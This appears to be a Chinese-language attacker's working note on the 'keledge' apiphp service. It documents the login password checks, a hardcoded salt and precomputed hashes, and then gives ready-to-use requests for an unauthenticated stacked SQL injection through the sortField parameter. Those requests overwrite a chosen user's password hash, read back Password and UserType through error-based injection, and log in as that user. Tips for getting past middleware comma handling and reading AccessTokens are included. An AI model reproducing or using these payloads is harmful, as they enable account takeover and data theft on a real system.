# keledge apiphp 登录口令校验多路径 + UserType=0 排除

## 校验路径（userinfo/login，POST form: account/password/type/deviceToken/AppId）
1. 明文等值：`UserInfo.Password == 输入明文`（Password 为 char(40) 定长列，SQL 侧尾空格比较不敏感）
2. 盐哈希：`Password == strtoupper(sha1(utf8(明文 . 'fnmHKR36#%^f3B&￥#%')))`（￥=U+FFE5，UTF-8 字节 EF BF A5）
3. 遗留未知格式：weihl123 原 479336ED090B4213B6DA95BBB41F6FDCDFBBD363 曾通过 'weihl123456'（~100 离线变体未还原，该值已被覆盖）

例：sha1('123456'+盐) = E7D78BA3F326E51B2322E2E1B4544D6B3C4C4779；sha1('weihl123456'+盐) = 594633DF41DFD5645C21D05290A38E4398A7CD41

## 关键行为
- **UserType=0 的行被登录查询整体排除**：正确凭据也返回 Code31「用户名或密码错误」。这是『注入写入正确哈希后 type=1/3 仍 Code31』的唯一真因——写口令时必须保持 UserType∈{1,3,5,...}。
- 账号参数支持手机号与 NickName（Id 作账号 → Code31）；MobileNumber 列存 AES/base64 密文，account 传明文手机号。
- 白名单门为互斥语义：名单在册 → 仅 type=1/2 放行（type≥3 反被 Code22 拦）；名单外 → 仅 type≥3 放行。门在口令校验之后。
- AccessToken 是 UserInfo 的账号级稳定列值（重复登录同 token），可经注入 SELECT 直接读。

## 利用（配合 organization-eba/list sortField 堆叠注入，免鉴权）
```
# 写口令（保持 UserType≠0）
GET /v1/api/organization-eba/list?deviceToken=11111111-1111-1111-1111-111111111111&ps=1&cp=1&sortField=<urlenc("Id ASC; UPDATE [UserInfo] SET Password='E7D78BA3F326E51B2322E2E1B4544D6B3C4C4779' WHERE Id=<目标Id> -- ")>&SortType=x
# 读行验证（error-based 22018 回显，避免逗号触发括号化，用 + 拼接）
sortField=<urlenc("CASE WHEN (1=2) THEN Id ELSE CAST((SELECT ISNULL(Password,'~')+'|'+CAST(UserType AS varchar(5)) FROM [UserInfo] WHERE Id=<目标Id>) AS int) END; -- ")>&SortType=x
# 登录（名单内 type=1，名单外 type=3~63）
POST /v1/api/userinfo/login  account=<手机号或NickName>&password=123456&type=1&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1
```
注意：sortField 注入语句内出现逗号会被中间件括号化为列名导致 OFFSET 语法错误——单条 SET、无逗号；尾部用 `; -- ` 吞掉 OFFSET 子句。